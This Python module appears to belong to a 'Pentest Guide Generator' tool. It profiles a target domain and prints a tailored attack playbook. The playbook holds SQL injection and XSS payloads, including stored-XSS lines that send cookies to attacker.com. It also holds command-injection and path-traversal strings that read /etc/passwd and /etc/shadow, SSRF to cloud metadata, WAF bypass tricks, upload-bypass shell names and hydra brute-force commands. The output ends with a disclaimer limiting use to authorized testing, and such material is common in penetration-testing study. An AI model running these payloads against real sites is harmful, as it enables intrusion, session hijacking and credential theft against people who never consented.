import re
from .profiler import profile_target, sanitize_target


def _detect_server_type(profile):
    headers_str = str(profile.get('headers', {}))
    techs = [t.lower() for t in profile.get('technologies', [])]

    if any('apache' in t for t in techs):
        return 'apache'
    if any('nginx' in t for t in techs):
        return 'nginx'
    if any('iis' in t for t in techs):
        return 'iis'
    if any('cloudflare' in t for t in techs):
        return 'cloudflare'
    if any('gunicorn' in t for t in techs):
        return 'python'
    if any('express' in t for t in techs):
        return 'node'
    if 'server' in profile.get('headers', {}):
        s = profile['headers']['Server'].lower()
        if 'apache' in s:
            return 'apache'
        if 'nginx' in s:
            return 'nginx'
        if 'iis' in s or 'microsoft-iis' in s:
            return 'iis'
        if 'cloudflare' in s:
            return 'cloudflare'
    return 'generic'


def _tech_specific_commands(server_type, domain):
    cmds = {
        'apache': f"""  - `nmap -sV --script=http-enum -p 80,443 {domain}`
  - `gobuster dir -u https://{domain} -w /usr/share/wordlists/dirb/common.txt -x php,html,txt`
  - `nikto -h https://{domain} -ssl`
  - `curl -I -X OPTIONS https://{domain}/`""",
        'nginx': f"""  - `nmap -sV --script=http-enum -p 80,443 {domain}`
  - `gobuster dir -u https://{domain} -w /usr/share/wordlists/dirb/common.txt -x php,html,conf`
  - `nikto -h https://{domain} -ssl`
  - Check for `.git/config` disclosure: `curl https://{domain}/.git/config`""",
        'iis': f"""  - `nmap -sV --script=http-enum -p 80,443 {domain}`
  - `gobuster dir -u https://{domain} -w /usr/share/wordlists/dirb/common.txt -x asp,aspx,txt`
  - Check for `web.config` backup: `curl https://{domain}/web.config`
  - Check `/_vti_bin/` for SharePoint""",
        'cloudflare': f"""  - `cloudfail --target {domain}`
  - Bypass WAF: `nmap -sV --script=http-waf-detect -p 80,443 {domain}`
  - Find real IP: `shodan search {domain}`
  - `curl -X OPTIONS https://{domain}/`""",
    }
    return cmds.get(server_type, f"""  - `nmap -sV --script=http-enum -p 80,443 {domain}`
  - `gobuster dir -u https://{domain} -w /usr/share/wordlists/dirb/common.txt`
  - `nikto -h https://{domain} -ssl`""")


def _cms_checks(cms_list, domain):
    if not cms_list:
        return ""

    checks = ""
    for c in cms_list:
        c = c.lower()
        if 'wordpress' in c:
            checks += f"""\n### WordPress-Specific
  - `wpscan --url https://{domain} --enumerate u,vp,vt`
  - Check `https://{domain}/wp-json/wp/v2/users`
  - Test `https://{domain}/wp-content/uploads/` for directory listing
  - Look for vulnerable plugins in response headers
  - Check `/xmlrpc.php` for bruteforce: `curl -d '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName></methodCall>' https://{domain}/xmlrpc.php`"""

        elif 'drupal' in c:
            checks += f"""\n### Drupal-Specific
  - `droopescan scan drupal -u https://{domain}`
  - Check `https://{domain}/user/register` for open registration
  - Test `https://{domain}/node/1` for access bypass
  - Check `/CHANGELOG.txt` for version disclosure"""

        elif 'joomla' in c:
            checks += f"""\n### Joomla-Specific
  - `joomscan -u https://{domain}`
  - Check `https://{domain}/administrator/` for admin panel
  - Test `https://{domain}/index.php?option=com_users&view=registration`
  - Check `/configuration.php.bak` for config backup"""

    return checks


def _waf_bypass_notes(waf_list):
    if not waf_list:
        return ""
    wafs = [w.lower() for w in waf_list]
    notes = "\n### WAF Bypass Techniques"
    if 'cloudflare' in ' '.join(wafs):
        notes += f"""
  - Use actual server IP instead of domain (check `securitytrails.com`)
  - Use HTTP instead of HTTPS: `curl http://{waf_list[0]}:80`
  - Add headers: `curl -H "X-Forwarded-For: 127.0.0.1"`
  - Rate-limit bypass: `--delay 5` in sqlmap"""
    notes += f"""
  - Encoding bypass: URL-encode payloads twice
  - Case variation: `<sCript>alert(1)</sCript>`
  - Comment injection: `/*!*/ OR 1=1--`
  - Using `\r\n` line feeds in headers"""
    return notes


def generate_guide(target):
    target_clean = sanitize_target(target)
    profile = profile_target(target)
    domain = profile.get('domain', target)
    title = profile.get('title', 'N/A')
    status_code = profile.get('status_code', 'N/A')
    techs = profile.get('technologies', [])
    cms = profile.get('cms', [])
    js_fw = profile.get('js_frameworks', [])
    sec_headers = profile.get('security_headers', [])
    waf = profile.get('waf', [])
    server_type = _detect_server_type(profile)
    error = profile.get('error')

    tech_lines = "\n".join(f"  ├── {t}" for t in techs) if techs else "  └── None detected"
    cms_lines = ", ".join(cms) if cms else "None detected"
    js_lines = ", ".join(js_fw) if js_fw else "None detected"
    sec_lines = "\n".join(f"  ├── {s}" for s in sec_headers) if sec_headers else "  └── None detected"
    waf_lines = ", ".join(waf) if waf else "None detected"

    server_commands = _tech_specific_commands(server_type, domain)
    cms_checks = _cms_checks(cms, domain)
    waf_notes = _waf_bypass_notes(waf)

    # Build a header displaying what was detected
    profile_block = f"""  ╔══════════════════════════════════════════════╗
  ║           TARGET INTELLIGENCE                ║
  ╚══════════════════════════════════════════════╝

  [+] Domain  : {domain}
  [+] Title   : {title}
  [+] Status  : {status_code}
  [+] Server  : {server_type.upper()}
  [+] CMS     : {cms_lines}
  [+] JS Libs : {js_lines}
  [+] WAF     : {waf_lines}

  ── Technologies ──
{tech_lines}

  ── Security Headers ──
{sec_lines}
"""

    guide = f"""╔══════════════════════════════════════════════════════════════╗
║           PENTEST GUIDE GENERATOR - RECON REPORT            ║
║           TARGET: {domain.upper():<39}║
╚══════════════════════════════════════════════════════════════╝

{profile_block}
╔══════════════════════════════════════════════════════════════╗
║              PHASE 1: PASSIVE RECONNAISSANCE                ║
╚══════════════════════════════════════════════════════════════╝

  ── Google Dorks ──
  site:{domain} intitle:login
  site:{domain} intitle:admin | intitle:dashboard
  site:{domain} filetype:pdf | filetype:sql | filetype:log
  site:{domain} inurl:admin | inurl:config | inurl:backup
  site:{domain} ext:php | ext:asp | ext:aspx
  site:{domain} intext:"sql syntax" | intext:"warning" | intext:"error"
  inurl:{domain} intitle:"index of"
  allinurl:{domain} "password" | "username" | "secret"

  ── Shodan ──
  shodan search hostname:{domain}
  shodan search ssl.cert.subject.CN:{domain}

  ── Wayback Machine ──
  curl "http://web.archive.org/cdx/search/cdx?url={domain}/*&output=text&fl=original,statuscode&collapse=urlkey" | sort -u

  ── Certificate Transparency ──
  curl -s "https://crt.sh/?q=%25.{domain}&output=json" | jq -r '.[].name_value' | sort -u

  ── DNS Enumeration ──
  dig any {domain} @8.8.8.8
  nslookup -type=any {domain}
  dnsrecon -d {domain}
  fierce --domain {domain}

  ── WHOIS Lookup ──
  whois {domain}

╔══════════════════════════════════════════════════════════════╗
║            PHASE 2: ACTIVE RECONNAISSANCE                   ║
╚══════════════════════════════════════════════════════════════╝

  ── Subdomain Enumeration ──
  subfinder -d {domain} -silent | tee subdomains.txt
  subfinder -d {domain} -silent | httpx -silent -mc 200,301,302,403 | tee live-subs.txt
  amass enum -passive -d {domain}
  assetfinder --subs-only {domain}
  findomain -t {domain}

  ── DNS Bruteforce ──
  gobuster dns -d {domain} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -t 50
  dnsx -d {domain} -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt

  ── Port Scanning ──
  nmap -sV -sC -p- {domain} -oN nmap_full_{domain}.txt
  nmap -sV --script=http-enum,ssl-enum-ciphers -p 80,443 {domain} -oN nmap_web_{domain}.txt
  rustscan -a {domain} -- -sV -sC

  ── Technology Detection ──
  whatweb {domain} -v --log-verbose=whatweb_{domain}.txt
  wappalyzer-cli https://{domain}
  curl -sI https://{domain}

  ── Directory Fuzzing ──{server_commands}

  ── Parameter Fuzzing ──
  ffuf -u https://{domain}/FUZZ -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -t 50
  arjun -u https://{domain}

  ── JavaScript Analysis ──
  curl -s https://{domain} | grep -oP 'src="[^"]+\.js"' | cut -d'"' -f2 | while read js; do curl -s "https://{domain}$js" >> js_files.txt; done
  linkfinder -i https://{domain} -o cli
  subjs -i https://{domain}
  jsubfinder -d {domain}

╔══════════════════════════════════════════════════════════════╗
║         PHASE 3: VULNERABILITY DISCOVERY                    ║
╚══════════════════════════════════════════════════════════════╝

  ── SQL Injection ──
  [*] Test Points: login forms, search bars, URL parameters, cookies

  Manual:
    - Add ' to all parameters and observe errors
    - Test with: ' OR '1'='1
    - Test with: " OR 1=1--
    - Time-based: ' OR SLEEP(5)--
    - UNION: ' UNION SELECT 1,2,3,4--

  Automated:
    sqlmap -u "https://{domain}/?id=1" --batch --banner
    sqlmap -u "https://{domain}/?id=1" --batch --dbs
    sqlmap -r request.txt --batch

  Error-based vectors:
    ' AND 1=CONVERT(int, @@version)--
    ' AND EXTRACTVALUE(1, CONCAT(0x7e, (SELECT @@version)))--

  ── Cross-Site Scripting (XSS) ──
  [*] Test Points: search boxes, comment forms, URL parameters, file uploads

  Reflected:
    <script>alert(1)</script>
    <img src=x onerror=alert(1)>
    "><script>alert(1)</script>
    '><script>alert(1)</script>

  Stored:
    <script>document.location='https://attacker.com/steal.php?c='+document.cookie</script>
    <img src=x onerror="fetch('https://attacker.com/'+document.cookie)">

  DOM Based:
    #<script>alert(1)</script>
    ?page=javascript:alert(1)

  Polyglot:
    jaVasCript:/*-/*`/*\`/*'/*"/**/(/* */oNcliCk=alert() )//%0D%0A%0D%0A/</stYle/</titLe/</teXtarEa/</scRipt/--!>\x3csVg/<sVg/oNloAd=alert()//>

  Automated:
    dalfox url https://{domain}
    xsstrike -u "https://{domain}/?q="

  ── Command Injection ──
  [*] Test Points: ping tools, nslookup forms, file uploads, email fields

    ; whoami
    | whoami
    `whoami`
    $(whoami)
    ; ls -la
    | dir
    & whoami &`
    || whoami
    ;cat /etc/passwd

  ── Directory Traversal / LFI ──
  [*] Test Points: file parameters, download scripts, image URLs

    ../../../etc/passwd
    ..\\..\\..\\windows\\win.ini
    ../../../../etc/shadow
    ....//....//....//etc/passwd
    ..%252f..%252f..%252fetc/passwd
    ?page=php://filter/convert.base64-encode/resource=index

  Automated:
    dotdotpwn -m http -h {domain} -s

  ── Server-Side Request Forgery (SSRF) ──
  [*] Test Points: webhooks, image URLs, file fetching, redirect parameters

    ?url=http://127.0.0.1:22
    ?url=http://[::1]:80
    ?url=file:///etc/passwd
    ?redirect=http://169.254.169.254/latest/meta-data/

  ── Insecure Direct Object References (IDOR) ──
  [*] Test Points: user IDs in URL, order numbers, file IDs

    /user/1 -> /user/2
    /download/123 -> /download/124
    ?invoice_id=1001 -> ?invoice_id=1002

  ── Open Redirect ──
  [*] Test Points: redirect parameters, return URLs, next parameters

    ?redirect=https://evil.com
    ?url=//evil.com
    ?next=@evil.com

  ── File Upload Bypass ──
  [*] Test Points: profile pictures, attachment uploads

    shell.php.jpg
    shell.php5
    shell.pHp
    shell.php%00.jpg
    shell.php;.jpg

  ── Rate Limiting / Bruteforce ──
  [*] Test Points: login forms, API endpoints, OTP fields, password reset

    hydra -l admin -P /usr/share/wordlists/rockyou.txt {domain} http-post-form "/login:user=^USER^&pass=^PASS^:F=incorrect"
    ffuf -w users.txt -w passwords.txt -u https://{domain}/login -X POST -d "user=FUZZ&pass=FUZ2Z" -fc 200

  ── Nuclei ──
  nuclei -u https://{domain} -t ~/nuclei-templates/ -severity critical,high,medium -o nuclei_{domain}.txt
  nuclei -u https://{domain} -t ~/nuclei-templates/cves/ -o nuclei_cves_{domain}.txt
  nuclei -u https://{domain} -t ~/nuclei-templates/exposed-panels/ -o panels_{domain}.txt

  ── Burp Suite Workflow ──
  1. Set proxy to 127.0.0.1:8080 with CA cert installed
  2. Spider the target and explore all functionality
  3. Send all requests to Intruder for parameter fuzzing
  4. Use Repeater for manual exploitation attempts
  5. Check Repeater responses for verbose errors, stack traces
  6. Use Sequencer for session token analysis
{_cms_checks(cms, domain)}{_waf_bypass_notes(waf)}

╔══════════════════════════════════════════════════════════════╗
║                    TOOLBOX SUMMARY                          ║
╚══════════════════════════════════════════════════════════════╝

  Recon      : subfinder, amass, assetfinder, findomain, dnsx
  Port Scan  : nmap, rustscan, masscan
  Web Crawl  : gospider, hakrawler, katana
  Fuzzing    : ffuf, gobuster, dirsearch, wfuzz
  Vuln Scan  : nuclei, nikto, wpscan, joomscan
  SQLi       : sqlmap, nosqli
  XSS        : dalfox, xsstrike
  SSRF       : ssrf-detector
  LFI        : dotdotpwn, lfisuite
  JS Scan    : linkfinder, subjs, jsubfinder
  Params     : arjun, x8, paramspider
  Recon All  : reconftw, lazyrecon

╔══════════════════════════════════════════════════════════════╗
║                      FINAL NOTES                            ║
╚══════════════════════════════════════════════════════════════╝

  [.] Always use a VPN/proxy chain when testing
  [.] Document everything with screenshots and timestamps
  [.] Check scope/terms before testing
  [.] Report findings responsibly
  [.] This guide is for AUTHORIZED testing only

  [!] DISCLAIMER: This guide is for educational purposes and
      authorized security testing only. Unauthorized testing
      against targets you do not own is illegal.

  ── Generated by Pentest Guide Generator ──
  ── Developer: Arkani ──
"""

    if error:
        guide = guide.replace(
            "╔══════════════════════════════════════════════╗\n  ║           TARGET INTELLIGENCE                ║\n  ╚══════════════════════════════════════════════╝",
            "╔══════════════════════════════════════════════╗\n  ║           TARGET INTELLIGENCE                ║\n  ╚══════════════════════════════════════════════╝\n\n  [!] Could not profile target: " + error
        )

    return guide
